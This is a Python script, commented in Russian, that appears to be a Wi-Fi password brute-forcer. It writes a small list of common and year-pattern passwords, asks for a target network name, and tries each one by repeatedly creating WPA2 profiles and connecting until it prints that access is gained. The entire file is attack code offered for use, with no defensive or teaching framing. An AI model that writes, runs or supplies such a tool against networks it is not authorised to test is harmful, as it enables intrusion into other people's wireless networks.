import pywifi
import time
import itertools
from pywifi import const

class JokexWiFi:
    def __init__(self, ssid):
        self.ssid = ssid
        self.wifi = pywifi.PyWiFi()
        self.iface = self.wifi.interfaces()[0]
        self.dict_file = "passwords.txt"

    def generate_base_dict(self):
        # Быстрая генерация топ-комбинаций перед стартом
        bases = ["12345678", "00000000", "qwertyui", "11111111", "password", "87654321"]
        with open(self.dict_file, "w") as f:
            for b in bases: f.write(f"{b}\n")
            # Генерация цифровых комбинаций 2000-2026
            for y in range(2000, 2027): f.write(f"{y}{y}\n")

    def try_connect(self, password):
        self.iface.disconnect()
        while self.iface.status() != const.IFACE_DISCONNECTED:
            pass
        
        profile = pywifi.Profile()
        profile.ssid = self.ssid
        profile.auth = const.AUTH_ALG_OPEN
        profile.akm.append(const.AKM_TYPE_WPA2PSK)
        profile.cipher = const.CIPHER_TYPE_CCMP
        profile.key = password

        self.iface.remove_all_network_profiles()
        tmp_profile = self.iface.add_network_profile(profile)
        self.iface.connect(tmp_profile)
        
        time.sleep(2.5) # Тайм-аут для ответа роутера
        return self.iface.status() == const.IFACE_CONNECTED

    def start(self):
        self.generate_base_dict()
        print(f"[*] Сниффинг сети: {self.ssid}")
        
        try:
            with open(self.dict_file, "r") as f:
                for line in f:
                    pwd = line.strip()
                    if len(pwd) < 8: continue
                    print(f"[>] Тест: {pwd}")
                    if self.try_connect(pwd):
                        print(f"\n[+] ДОСТУП ПОЛУЧЕН: {pwd}")
                        return
            print("[-] Пароль не найден в базе.")
        except Exception as e:
            print(f"[-] Системная ошибка: {e}")

if __name__ == "__main__":
    target = input("SSID: ")
    scanner = JokexWiFi(target)
    scanner.start()
